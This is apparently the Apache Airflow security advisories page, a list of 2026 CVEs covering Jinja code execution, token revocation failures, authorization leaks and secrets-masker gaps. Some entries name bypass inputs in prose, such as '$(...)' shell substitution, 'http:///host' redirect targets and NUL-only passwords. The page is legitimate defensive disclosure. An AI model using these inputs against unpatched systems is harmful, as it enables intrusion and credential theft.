---
title: Apache Airflow security advisories
description: Security information for Apache Airflow
layout: single
---

# Reporting

Do you want to disclose a potential security issue for Apache Airflow? Send your report to the [Apache Airflow Security Team](mailto:security@airflow.apache.org?subject=Airflow).

You can read more about the security policy on:

- [Apache Airflow security model](https://airflow.apache.org/docs/apache-airflow/stable/security/security_model.html)


# Advisories

This section is experimental: it provides advisories since 2023 and may lag behind the official CVE publications. It may also lack details found on the project security page linked above. If you have any feedback on how you would like this data to be provided, you are welcome to reach out on our public [mailinglist](/mailinglist) or privately on [security@apache.org](mailto:security@apache.org)
{.bg-warning}

## BigQueryToMySqlOperator renders dataset_id and table_id twice, evaluating Jinja ## { #CVE-2026-149052 }

CVE-2026-149052 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-149052) [\[CVE json\]](./CVE-2026-149052.cve.json) [\[OSV json\]](./CVE-2026-149052.osv.json)



_Last updated: 2026-12-11T14:01:28.075Z_

### Affected

* Apache Airflow Google provider from 10.14.0 before 23.1.0


### Description

The Google provider&#x27;s BigQueryToMySqlOperator rendered its dataset_id and table_id template fields twice. When a Dag passes a value a user controls (a Dag param, the Dag run conf, or an upstream task&#x27;s output) into one of these fields, a user who can trigger that Dag can run code on the worker and read the credentials of any connection. Users are advised to upgrade apache-airflow-providers-google to 23.1.0 or later.

### References
* https://github.com/apache/airflow/pull/77972
* https://lists.apache.org/thread/834brbb1fly99ynhfj6npp1px3ll9xkv


### Credits
* Claude Security Scans (tool)
* Niko Oliveira (remediation developer)


## AwsToAwsBaseOperator renders dest_aws_conn_id twice, evaluating Dag run conf as Jinja ## { #CVE-2026-149051 }

CVE-2026-149051 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-149051) [\[CVE json\]](./CVE-2026-149051.cve.json) [\[OSV json\]](./CVE-2026-149051.osv.json)



_Last updated: 2026-12-11T14:01:05.942Z_

### Affected

* Apache Airflow Amazon provider from 9.34.0 before 9.42.0


### Description

The Amazon provider&#x27;s AwsToAwsBaseOperator rendered its source connection id a second time as the unset dest_aws_conn_id. When a Dag passes a value a user controls (for example a Dag param) into source_aws_conn_id and leaves dest_aws_conn_id unset, a user who can trigger that Dag can run code on the worker and read the credentials of any connection. Users are advised to upgrade apache-airflow-providers-amazon to 9.42.0 or later.

### References
* https://github.com/apache/airflow/pull/77911
* https://lists.apache.org/thread/pxktmc9xp3mjfk15vsxndljjxdvd9rh8


### Credits
* Claude Security Scans (tool)
* Niko Oliveira (remediation developer)


## FAB auth manager: logout leaves the server-side session alive, so a copied cookie keeps minting JWTs ## { #CVE-2026-146866 }

CVE-2026-146866 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-146866) [\[CVE json\]](./CVE-2026-146866.cve.json) [\[OSV json\]](./CVE-2026-146866.osv.json)



_Last updated: 2026-12-11T14:01:25.264Z_

### Affected

* Apache Airflow FAB provider from 3.0.2 before 3.12.0


### Description

In the Apache Airflow FAB auth manager, logout did not end the server-side session. Anyone holding a copy of a user&#x27;s session cookie could keep using it after logout to obtain new API tokens for that user. Users are advised to upgrade apache-airflow-providers-fab to 3.12.0 or later.

### References
* https://github.com/apache/airflow/pull/77619
* https://lists.apache.org/thread/1qmlnhsffl1tk4s0vvkkft0bndtfhc24


### Credits
* Claude Security Scans (tool)
* Kevin Yang (remediation developer)


## Execution API: deferred-task trigger kwargs stored unencrypted in the metadata database ## { #CVE-2026-146862 }

CVE-2026-146862 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-146862) [\[CVE json\]](./CVE-2026-146862.cve.json) [\[OSV json\]](./CVE-2026-146862.osv.json)



_Last updated: 2026-12-14T12:54:09.478Z_

### Affected

* Apache Airflow from 3.0.0 before 3.4.1


### Description

Since Airflow 3.0, the trigger kwargs of deferred tasks were written to the metadata database in plaintext instead of being Fernet-encrypted as documented. Anyone who could read the metadata database without holding the Fernet key, such as a read-only database user or someone with access to a replica, backup or dump, could read secrets that tasks passed to their triggers. In 3.4.1, existing plaintext rows are encrypted when a triggerer picks them up or when `airflow rotate-fernet-key` is run, but backups and dumps taken before the upgrade still contain plaintext kwargs. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/77614
* https://lists.apache.org/thread/x710gyg4ydf59s1ckf9v0wkfro2lktq1


### Credits
* Jed Cunningham (finder)
* Ash Berlin-Taylor (finder)
* Jed Cunningham (remediation developer)


## DagWarnings API leaks code from co-located Dags the user cannot read ## { #CVE-2026-146861 }

CVE-2026-146861 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-146861) [\[CVE json\]](./CVE-2026-146861.cve.json) [\[OSV json\]](./CVE-2026-146861.osv.json)



_Last updated: 2026-12-14T12:51:59.939Z_

### Affected

* Apache Airflow from 3.2.0 before 3.4.1


### Description

When several Dags are defined in one Dag file, the "runtime varying value" Dag warning quotes the source of every flagged call in that file and is stored on every Dag the file produces. GET /api/v2/dagWarnings returned that text to any user who could read one Dag in the file and read Dag warnings, disclosing code (such as commands, SQL, bucket or host names) of other Dags in the same file that the user had no permission to read. This requires a flagged DAG(...), operator or task-decorator call with a runtime-varying argument (for example datetime.now()) and the default [dag_processor] dag_version_inflation_check_level = warning. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/76457
* https://lists.apache.org/thread/0znk83mb3gyz2pl2tw0cjwpqvl19snzs


### Credits
* Claude Security Scans (tool)
* Pierre Jeambrun (remediation developer)


## Connections test endpoint reuses stored credentials with a caller-supplied extra or schema ## { #CVE-2026-146860 }

CVE-2026-146860 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-146860) [\[CVE json\]](./CVE-2026-146860.cve.json) [\[OSV json\]](./CVE-2026-146860.osv.json)



_Last updated: 2026-12-14T12:54:36.264Z_

### Affected

* Apache Airflow from 3.1.7 before 3.4.1


### Description

When connection testing is enabled ([core] test_connection, disabled by default), a user allowed to test Connections but not to read their stored secrets could call POST /api/v2/connections/test for an existing Connection with a modified extra, or with a schema containing a URL authority. Airflow reused the stored password and extra secrets for the test, disclosing them to the caller or sending them to a host the caller chose. This is an incomplete fix of the earlier host/port check, which did not cover the schema, connection type, login or extra fields. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/76453
* https://github.com/apache/airflow/pull/76458
* https://github.com/apache/airflow/pull/78046
* https://lists.apache.org/thread/lyhs2168vo72lo3jf6f87h6nhwgpv6fr


### Credits
* Evan Ricafort (@evanricafort) of Invalid Web Security (finder)
* Zachariah Mithani (@zachariah-mithani, AploSec) (finder)
* Asaf Shamir (GitHub: TheCyberMessi) (finder)
* Ravi Gohel (@ravigohel142996) (finder)
* Pierre Jeambrun (remediation developer)


## FAB auth manager: get_authorized_assets returns all assets to users without Assets read ## { #CVE-2026-141403 }

CVE-2026-141403 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-141403) [\[CVE json\]](./CVE-2026-141403.cve.json) [\[OSV json\]](./CVE-2026-141403.osv.json)



_Last updated: 2026-12-11T14:01:26.775Z_

### Affected

* Apache Airflow FAB provider from 3.9.0 before 3.12.0


### Description

In the Apache Airflow FAB provider (apache-airflow-providers-fab), the FAB auth manager returned every asset as readable to any authenticated user, including users whose role does not grant read access to Assets. A user whose role allows reading Dags but not Assets could therefore see the names and URIs of the assets those Dags are scheduled on, through the Dag details API and the Dag dependencies view, even though the assets endpoints correctly refused them. Only deployments that use the FAB auth manager with custom roles granting Dag read without Assets read are affected. Users are recommended to upgrade to apache-airflow-providers-fab 3.12.0 or later.

### References
* https://github.com/apache/airflow/pull/77922
* https://lists.apache.org/thread/r5o3sr66tkfsyy1w9d75o49jvfq1r2z1


### Credits
* Benny Hsiao (ChickenBenny) (finder)
* Kevin Yang (remediation developer)


## FAB auth manager: the /pluginsv2 app uses signed-cookie sessions that password reset cannot revoke ## { #CVE-2026-141357 }

CVE-2026-141357 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-141357) [\[CVE json\]](./CVE-2026-141357.cve.json) [\[OSV json\]](./CVE-2026-141357.osv.json)



_Last updated: 2026-12-10T11:40:51.625Z_

### Affected

* Apache Airflow FAB provider before 3.12.0


### Description

With the Apache Airflow FAB auth manager and an Airflow 2 style plugin mounted at /pluginsv2, sessions opened at /pluginsv2 were signed-cookie sessions not stored in the session table. A password reset, logout or the session's maximum lifetime did not end them, so someone already holding such a cookie kept obtaining API tokens for the user. Users are advised to upgrade apache-airflow-providers-fab to 3.12.0 or later.

### References
* https://github.com/apache/airflow/pull/77620
* https://lists.apache.org/thread/s393y4syyd5stxjjy7jyqd3z1ql6hhwp


### Credits
* Claude Security Scans (tool)
* Kevin Yang (remediation developer)


## Hugging Face StreamDatasetOperator: push_to_hub publishes worker files named in an outside dataset ## { #CVE-2026-141125 }

CVE-2026-141125 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-141125) [\[CVE json\]](./CVE-2026-141125.cve.json) [\[OSV json\]](./CVE-2026-141125.osv.json)



_Last updated: 2026-12-10T11:42:03.864Z_

### Affected

* Apache Airflow Huggingface provider from 0.1.0 before 0.1.1


### Description

In the Apache Airflow Hugging Face provider (apache-airflow-providers-huggingface), when a Dag uses StreamDatasetOperator to copy a dataset from the Hugging Face Hub, anyone who can commit to that source dataset could name local files or URLs in a media column (such as an Image or Audio column). The Airflow worker then read those files or URLs and published their contents into the target repository, which could expose worker secrets such as a service account token or credential files. The attacker needs no Airflow account. Users are recommended to upgrade to apache-airflow-providers-huggingface 0.1.1 or later, which no longer embeds such external files unless the Dag author explicitly opts in.

### References
* https://github.com/apache/airflow/pull/77646
* https://lists.apache.org/thread/0sfxshwp3fpk8n0lb0x2qmtqokh1o46r


### Credits
* Claude Security Scans (tool)
* Kaxil Naik (remediation developer)


## FAB auth manager: password change does not revoke outstanding API JWTs ## { #CVE-2026-140280 }

CVE-2026-140280 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-140280) [\[CVE json\]](./CVE-2026-140280.cve.json) [\[OSV json\]](./CVE-2026-140280.osv.json)



_Last updated: 2026-12-10T11:39:28.624Z_

### Affected

* Apache Airflow FAB provider before 3.12.0


### Description

In the Apache Airflow FAB auth manager (apache-airflow-providers-fab), changing or resetting a user's password did not end the access that user already held: the API/UI JWTs already issued to them stayed valid, and once the session table grew past its size cap, their existing UI sessions were not invalidated either. An attacker who had already obtained a user's token or session cookie could keep using it, and renew the token through the token endpoint, with that user's permissions after the password was changed or reset. Users are advised to upgrade apache-airflow-providers-fab to 3.12.0 or later.

### References
* https://github.com/apache/airflow/pull/77138
* https://lists.apache.org/thread/slh9dt65oz3fy6hf4gy1kfk36cxt3k3h


### Credits
* Shivang Tiwari (GitHub: shivang1209-dot) (finder)
* Aman Rawat (GitHub: theamanrawat) (finder)
* Neo by ProjectDiscovery (finder)
* Binbin Xu (Tencent CodeBuddy Security) (finder)
* Kevin Yang (remediation developer)


## Logout: revoked API token accepted again when revocation cleanup runs inside the expiry leeway ## { #CVE-2026-140279 }

CVE-2026-140279 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-140279) [\[CVE json\]](./CVE-2026-140279.cve.json) [\[OSV json\]](./CVE-2026-140279.osv.json)



_Last updated: 2026-12-14T12:53:45.777Z_

### Affected

* Apache Airflow before 3.4.1


### Description

In Apache Airflow, when the periodic revoked-token cleanup ran within `[api_auth] jwt_leeway` (default 10 seconds) of a logged-out token's expiry, the API accepted that token again. Anyone holding a copy of a user's token after logout could use it to get a new token without signing in. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/77793
* https://lists.apache.org/thread/1pxlt3n4pnm07y7mdyx2xz5qcrv38hnx


### Credits
* Andrew Rukin (Arenadata) (finder)
* Pierre Jeambrun (remediation developer)


## Logout revokes only one of several same-named _token cookies ## { #CVE-2026-140278 }

CVE-2026-140278 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-140278) [\[CVE json\]](./CVE-2026-140278.cve.json) [\[OSV json\]](./CVE-2026-140278.osv.json)



_Last updated: 2026-12-14T12:53:15.496Z_

### Affected

* Apache Airflow before 3.4.1


### Description

In Apache Airflow, logout revoked only one of several same-named `_token` cookies set at different paths (for example after a deployment moved from / to a subpath). An attacker who already held the other token kept API access after the user logged out, until that token expired. This is an incomplete fix of CVE-2026-86473: users who applied the fix for CVE-2026-86473 should also apply this one. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/77796
* https://www.cve.org/CVERecord?id=CVE-2026-86473
* https://lists.apache.org/thread/hnmx110ns6pmj6oz11ln5lk8dgdl43x6


### Credits
* Andrew Rukin (Arenadata) (finder)
* Pierre Jeambrun (remediation developer)


## HITL detail API returns task instances without Task Instance read ## { #CVE-2026-140277 }

CVE-2026-140277 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-140277) [\[CVE json\]](./CVE-2026-140277.cve.json) [\[OSV json\]](./CVE-2026-140277.osv.json)



_Last updated: 2026-12-14T12:52:54.086Z_

### Affected

* Apache Airflow from 3.1.0 before 3.4.1


### Description

In Apache Airflow, the Human-in-the-loop (HITL) detail API endpoints checked only the HITL detail permission and not Task Instance read, so an authenticated user allowed to read HITL details for a Dag could obtain details of task instances they were not permitted to read. This is an incomplete fix of CVE-2026-38743: users who applied the fix for CVE-2026-38743 should also apply this one. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/77794
* https://www.cve.org/CVERecord?id=CVE-2026-38743
* https://lists.apache.org/thread/mtwv8v8zdv7xzn27sp3jd4xwnc078mvh


### Credits
* Claude Security Scans (tool)
* Pierre Jeambrun (remediation developer)


## is_safe_url open redirect bypass via scheme-prefixed triple-slash and double-encoded backslash ## { #CVE-2026-137659 }

CVE-2026-137659 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-137659) [\[CVE json\]](./CVE-2026-137659.cve.json) [\[OSV json\]](./CVE-2026-137659.osv.json)



_Last updated: 2026-12-14T15:59:02.149Z_

### Affected

* Apache Airflow from 3.0.0 before 3.4.1


### Description

The fix for CVE-2026-40961 in Apache Airflow was incomplete. is_safe_url, which checks the post-login redirect target, still accepted scheme-prefixed triple-slash targets (http:///host) and double-encoded backslash targets, and the login endpoints then redirected to the original, unvalidated value. An unauthenticated attacker could send a crafted Airflow login link that redirects a user to an attacker-controlled site right after they log in. Users who already upgraded for CVE-2026-40961 must also apply this fix: upgrade to apache-airflow-core 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/77797
* https://lists.apache.org/thread/4vy2hnhbscptpho3zj283yl4z0nsnq6c
* https://www.cve.org/CVERecord?id=CVE-2026-40961


### Credits
* 20hyo (finder)
* Pierre Jeambrun (remediation developer)


## S3ToAzureBlobStorageOperator disables S3 TLS verification by default ## { #CVE-2026-129509 }

CVE-2026-129509 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-129509) [\[CVE json\]](./CVE-2026-129509.cve.json) [\[OSV json\]](./CVE-2026-129509.osv.json)



_Last updated: 2026-11-18T09:37:20.922Z_

### Affected

* Apache Airflow Microsoft Azure provider from 10.2.0 before 15.3.1


### Description

In the Apache Airflow Microsoft Azure provider 10.2.0 through 15.3.0, `S3ToAzureBlobStorageOperator` turned off TLS certificate verification for its connection to Amazon S3 by default (`s3_verify=False`), whatever the AWS connection's own verification settings were. An attacker positioned on the network between an Airflow worker and S3 could intercept that traffic, read the signed requests and alter the listed object keys and the copied file contents. Deployments are affected when a Dag uses `S3ToAzureBlobStorageOperator` without setting `s3_verify`. Users are advised to upgrade to apache-airflow-providers-microsoft-azure 15.3.1 or later, which uses the AWS connection's verification settings by default.

### References
* https://github.com/apache/airflow/pull/76222
* https://lists.apache.org/thread/z6o61d0h81o1f9bgdrn4d9jl24o7shmh


### Credits
* Claude Security Scans (tool)
* Jarek Potiuk (remediation developer)


## API: GET /backfills authorizes on the body dag_id but lists backfills for the query dag_id ## { #CVE-2026-129508 }

CVE-2026-129508 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-129508) [\[CVE json\]](./CVE-2026-129508.cve.json) [\[OSV json\]](./CVE-2026-129508.osv.json)



_Last updated: 2026-12-14T12:51:26.954Z_

### Affected

* Apache Airflow from 3.0.0 before 3.4.1


### Description

In Apache Airflow, the list backfills API endpoint checked permissions against the Dag named in the request body but returned the backfills of the Dag named in the query string. An authenticated user who could read the runs of any one Dag could read other Dags' backfills, including their run configuration. Users are advised to upgrade to Apache Airflow 3.4.1 or later.

### References
* https://github.com/apache/airflow/pull/77795
* https://lists.apache.org/thread/7yrnqkdkz6k3wg539r9b677m2g6zvc3z


### Credits
* Antonio Alonso-Stepanov (finder)
* Royce Lu (finder)
* Jay Chen (finder)
* Bo Qu (finder)
* Alex Palinkash (finder)
* Pierre Jeambrun (remediation developer)


## Code execution on the worker via Jinja in TaskFlow decorator arguments ## { #CVE-2026-120353 }

CVE-2026-120353 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-120353) [\[CVE json\]](./CVE-2026-120353.cve.json) [\[OSV json\]](./CVE-2026-120353.osv.json)



_Last updated: 2026-11-26T18:29:29.470Z_

### Affected

* Apache Airflow Standard provider from 0.3.0 before 1.22.0
* Apache Airflow CNCF Kubernetes provider from 10.5.0 before 11.0.0
* Apache Airflow Common SQL provider from 1.32.0 before 3.0.0
* Apache Airflow Common Ai provider from 0.1.0 before 1.2.0


### Description

The Apache Airflow TaskFlow decorators @task.bash, @task.sql, @task.analytics, @task.kubernetes_cmd and the common.ai decorators (@task.llm, @task.agent, @task.llm_sql, @task.llm_branch, @task.llm_file_analysis, @task.llm_schema_compare) rendered Jinja templates a second time after the task runner had already rendered them, so any value copied into env, op_args, op_kwargs or the returned prompt, command or SQL was evaluated as a template on the worker. An attacker who can only trigger a Dag run (for example a user with trigger permission supplying run conf), or who controls text that a Dag passes into one of these decorators as an argument or prompt (for example a ticket or a downloaded document), could run arbitrary commands on the worker and read connection passwords and Variables, in any deployment that uses an affected decorator in a Dag that passes such input through env, parameters or prompt. Users are recommended to upgrade apache-airflow-providers-standard to 1.22.0, apache-airflow-providers-cncf-kubernetes to 11.0.0, apache-airflow-providers-common-sql to 3.0.0 and apache-airflow-providers-common-ai to 1.2.0 or later.

### References
* https://github.com/apache/airflow/pull/76244
* https://lists.apache.org/thread/6szpozm1htzv0cyn11vc6m3pj8xz97nj


### Credits
* Claude Security Scans (tool)
* Sonar (finder)
* Jarek Potiuk (remediation developer)


## FAB auth manager issues API tokens without a valid password for accounts that have no local password ## { #CVE-2026-120352 }

CVE-2026-120352 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-120352) [\[CVE json\]](./CVE-2026-120352.cve.json) [\[OSV json\]](./CVE-2026-120352.osv.json)



_Last updated: 2026-12-10T11:39:58.794Z_

### Affected

* Apache Airflow FAB provider from 2.0.0 before 3.12.0


### Description

In the Apache Airflow FAB provider (apache-airflow-providers-fab), the FAB auth manager's API token endpoint (POST /auth/token) fell back to checking the local password database for every configured authentication type, and its password check could be passed with a password made only of NUL characters. An unauthenticated network client who knows a user name or e-mail address could use this to obtain a valid API token for any account that has no local password, including Admin accounts. This affects deployments that use the FAB auth manager with OAuth, LDAP or REMOTE_USER login, where accounts are registered at first login without a local password (this bypasses single sign-on and any second factor in front of it), and deployments using the default database authentication whose users were loaded with "airflow users import". Accounts created with a real local password, and deployments using the default Simple auth manager, are not affected. Users are recommended to upgrade to apache-airflow-providers-fab 3.12.0 or later, which uses only the configured authentication type when creating tokens and rejects empty and NUL-only passwords.

### References
* https://github.com/apache/airflow/pull/76231
* https://github.com/apache/airflow/pull/77660
* https://lists.apache.org/thread/bd7wkvnjzz6pnz3v4tcqy2gj86jqjx52


### Credits
* Claude Security Scans (tool)
* KietNA (NCS Group) (finder)
* LuanPV (NCS Group) (finder)
* Jarek Potiuk (remediation developer)
* Kevin Yang (remediation developer)


## Asset events API discloses Dag runs of Dags the user is not allowed to read ## { #CVE-2026-120351 }

CVE-2026-120351 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-120351) [\[CVE json\]](./CVE-2026-120351.cve.json) [\[OSV json\]](./CVE-2026-120351.osv.json)



_Last updated: 2026-11-30T23:59:20.769Z_

### Affected

* Apache Airflow from 2.4.0 before 3.0.0
* Apache Airflow from 3.0.0 before 3.4.0


### Description

In Apache Airflow 2.4.0 through 3.3.x, an authenticated user who may read only some Dags could see Dag runs of other Dags through the asset events API. The asset events returned by `GET /api/v2/assets/events` (`GET /api/v1/datasets/events` in Airflow 2) and by the upstream asset events endpoint of a Dag run listed every Dag run an event had triggered, including run IDs, dates and states of Dags the user is not allowed to read. Only deployments that restrict users to a subset of Dags are affected. Users are advised to upgrade to Apache Airflow 3.4.0 or later; Airflow 2 has reached end of life and will not receive a fix.

### References
* https://github.com/apache/airflow/pull/76234
* https://lists.apache.org/thread/fssyqpz6dvz37zr2tjn6dys4qsqgy7kg


### Credits
* Antonio Alonso-Stepanov (finder)
* Jarek Potiuk (remediation developer)


## Logout token revocation fails open; errors silently swallowed ## { #CVE-2026-113508 }

CVE-2026-113508 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-113508) [\[CVE json\]](./CVE-2026-113508.cve.json) [\[OSV json\]](./CVE-2026-113508.osv.json)



_Last updated: 2026-11-09T09:46:09.985Z_

### Affected

* Apache Airflow before 3.4.0


### Description

Apache Airflow's logout endpoint attempted to revoke the presented token on the server, but any failure during revocation was silently ignored and logout still reported success. When the auth manager redirects logout to an external logout URL (for example the FAB or Keycloak auth managers), server-side revocation is the only thing that invalidates the Airflow token; it failed on database errors and, reliably, for tokens from an external issuer accepted via `[api_auth] trusted_jwks_url` whose token identifier is longer than 32 characters. Anyone holding a copy of a user's token from before logout could keep using it against the Airflow API until it expired. Users are advised to upgrade to apache-airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/73562
* https://github.com/apache/airflow/pull/73788
* https://lists.apache.org/thread.html/6t892ozodb9f3498jrsc8k0crbdnm7no


### Credits
* Claude Security Scans (tool)
* Pierre Jeambrun (remediation developer)
* Jarek Potiuk (remediation developer)


## Secrets masker: pattern-based masking bounded at depth 5 returns deeply-nested registered secrets in cleartext ## { #CVE-2026-113504 }

CVE-2026-113504 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-113504) [\[CVE json\]](./CVE-2026-113504.cve.json) [\[OSV json\]](./CVE-2026-113504.osv.json)



_Last updated: 2026-11-17T15:11:14.045Z_

### Affected

* Apache Airflow from 2.1.1 before 3.0.0
* Apache Airflow before 3.4.0


### Description

Apache Airflow&#x27;s secrets masker stopped descending into nested structures after five levels, so a secret registered with the masker — for example a Connection password or a Variable value — that appeared more than five containers deep under non-sensitive keys was shown in cleartext in task logs and rendered template fields. A user who can read task logs or rendered templates, but is not meant to see those secrets, could read them. Users are advised to upgrade to apache-airflow 3.4.0 or later. Airflow 2.x is also affected; Airflow 2 has reached end of life and will not receive a fix, so Airflow 2 users should upgrade to Apache Airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/73793
* https://lists.apache.org/thread.html/c0bzrpq913qh7srwdmx0smvt1tgvthrr


### Credits
* Gjoko Krstic, Zero Science Lab (finder)
* Jarek Potiuk (remediation developer)


## Connections API: async connection test authorizes create at enqueue but overwrites a later-created connection at commit ## { #CVE-2026-111455 }

CVE-2026-111455 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111455) [\[CVE json\]](./CVE-2026-111455.cve.json) [\[OSV json\]](./CVE-2026-111455.osv.json)



_Last updated: 2026-11-09T09:06:31.180Z_

### Affected

* Apache Airflow from 3.3.0 before 3.4.0


### Description

Apache Airflow's asynchronous connection test checked permissions when the test was queued — only create permission when the connection ID did not exist yet — but, when the test completed with `commit_on_success`, wrote the tested connection under that ID. A user allowed to create but not edit connections could overwrite a connection someone else had created in the meantime. Only deployments that enable the non-default `[core] test_connection` setting are affected. Users are advised to upgrade to apache-airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/74837
* https://lists.apache.org/thread.html/j3tqo8wd53mcyvkkw4z5pnt9tckks0j2


### Credits
* Evan Ricafort (@evanricafort) of Invalid Web Security (finder)
* Jarek Potiuk (remediation developer)


## API: asset endpoints return scheduled/producing/consuming Dag IDs the caller cannot read ## { #CVE-2026-111454 }

CVE-2026-111454 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111454) [\[CVE json\]](./CVE-2026-111454.cve.json) [\[OSV json\]](./CVE-2026-111454.osv.json)



_Last updated: 2026-11-17T15:11:19.637Z_

### Affected

* Apache Airflow from 2.4.0 before 3.0.0
* Apache Airflow before 3.4.0


### Description

Apache Airflow&#x27;s asset API endpoints returned the IDs of Dags that are scheduled on, produce, or consume an asset without checking whether the caller may read those Dags. An authenticated user with asset read access could learn the IDs of Dags they are not authorized to see. Users are advised to upgrade to apache-airflow 3.4.0 or later. Airflow 2.x is also affected; Airflow 2 has reached end of life and will not receive a fix, so Airflow 2 users should upgrade to Apache Airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/74836
* https://lists.apache.org/thread.html/9n0sxown9kcjkc6pcx4zvv6gdhbmqvw9


### Credits
* Zhixi "Jace" Sun, independent security researcher (finder)
* Jarek Potiuk (remediation developer)


## API: asset queuedEvents DELETE checks Dag edit on a ?dag_id query value but deletes rows for every readable Dag ## { #CVE-2026-111453 }

CVE-2026-111453 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111453) [\[CVE json\]](./CVE-2026-111453.cve.json) [\[OSV json\]](./CVE-2026-111453.osv.json)



_Last updated: 2026-11-09T09:10:56.620Z_

### Affected

* Apache Airflow from 3.3.2 before 3.4.0


### Description

Apache Airflow's API endpoint for deleting an asset's queued events checked Dag edit permission against the `dag_id` query parameter, but deleted the queued events of every Dag the caller could read. An authenticated user with edit permission on one Dag and read access to others could suppress asset-triggered runs of Dags they cannot edit. This is an incomplete fix for CVE-2026-75157: users who upgraded to apache-airflow 3.3.2 for that fix are still affected and should upgrade to apache-airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/74839
* https://www.cve.org/CVERecord?id=CVE-2026-75157
* https://lists.apache.org/thread.html/z212137tkfobdgl0hnos7qg6w6r1mxw5


### Credits
* hataehoon (finder)
* Jarek Potiuk (remediation developer)


## Secrets masker: camelCase key names (privateKey, connectionString, webhookUrl) not matched against the sensitive-field list ## { #CVE-2026-111452 }

CVE-2026-111452 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111452) [\[CVE json\]](./CVE-2026-111452.cve.json) [\[OSV json\]](./CVE-2026-111452.osv.json)



_Last updated: 2026-11-17T15:11:22.109Z_

### Affected

* Apache Airflow from 2.1.0 before 3.0.0
* Apache Airflow before 3.4.0


### Description

Apache Airflow&#x27;s secrets masker matched sensitive key names only in their snake_case form, so values stored under camelCase keys such as `privateKey`, `connectionString`, `webhookUrl` or `accessKey` — for example in a Connection&#x27;s extra or a Variable — were not redacted in task logs, rendered template fields or API responses. A user who can read task logs or rendered templates, but is not meant to see those credentials, could read them in cleartext. Users are advised to upgrade to apache-airflow 3.4.0 or later. Airflow 2.x is also affected; Airflow 2 has reached end of life and will not receive a fix, so Airflow 2 users should upgrade to Apache Airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/74840
* https://lists.apache.org/thread.html/n0qggmo6o10hxojqr26gp4b2fqjpzzk2


### Credits
* Anass Bali / 0xbaas (finder)
* Jarek Potiuk (remediation developer)


## SSHRemoteJobOperator: `environment` values are executed as shell on the remote host ## { #CVE-2026-111422 }

CVE-2026-111422 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111422) [\[CVE json\]](./CVE-2026-111422.cve.json) [\[OSV json\]](./CVE-2026-111422.osv.json)



_Last updated: 2026-10-26T23:27:54.285Z_

### Affected

* Apache Airflow SSH provider from 4.3.0 before 7.0.1


### Description

In apache-airflow-providers-ssh before 7.0.1, SSHRemoteJobOperator quoted the values of its templated `environment` parameter only once, although they are placed inside an already-quoted wrapper script, so shell syntax such as `$(...)` in a value was executed on the remote SSH host. In a Dag that passes trigger-time input such as `params` or `dag_run.conf` into `environment`, a user who can trigger that Dag but cannot author Dags could run arbitrary commands on the remote host as the SSH connection&#x27;s user. Users are advised to upgrade apache-airflow-providers-ssh to 7.0.1 or later.

### References
* https://github.com/apache/airflow/pull/74810
* https://lists.apache.org/thread/k159xrq1tbgmkvl24j63g12qh0mczk79
* https://airflow.apache.org/docs/apache-airflow-providers-ssh/7.0.1/changelog.html


### Credits
* Enrico Maria Carmona, Serasoft S.r.l. (finder)
* Kaxil Naik (remediation developer)


## Execution API: set_xcom skips the reserved-key check, so task-written XComs instantiate airflow.* classes on the API server ## { #CVE-2026-111421 }

CVE-2026-111421 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2026-111421) [\[CVE json\]](./CVE-2026-111421.cve.json) [\[OSV json\]](./CVE-2026-111421.osv.json)



_Last updated: 2026-11-09T09:15:27.958Z_

### Affected

* Apache Airflow from 3.0.0 before 3.4.0


### Description

Apache Airflow's Task Execution API stored XCom values written by a task without the reserved-key check applied elsewhere, so a Dag author's task could write an XCom that, when a user later viewed it through the API with deserialization enabled, made the API server instantiate classes from the `airflow.*` namespace with arguments the Dag author chose. This is an incomplete fix for CVE-2026-59242: users who applied that fix in apache-airflow 3.3.1 remain affected through this route and should upgrade to apache-airflow 3.4.0 or later.

### References
* https://github.com/apache/airflow/pull/72718
* https://github.com/apache/airflow/pull/74829
* https://www.cve.org/CVERecord?id=CVE-2026-59242
* https://lists.apache.org/thread.html/pwdwx354tv0x3m8wzfhh59r6wyztj2lk


### Credits
* Qi Qin of depthfirst (finder)
* Hama1cco (finder)
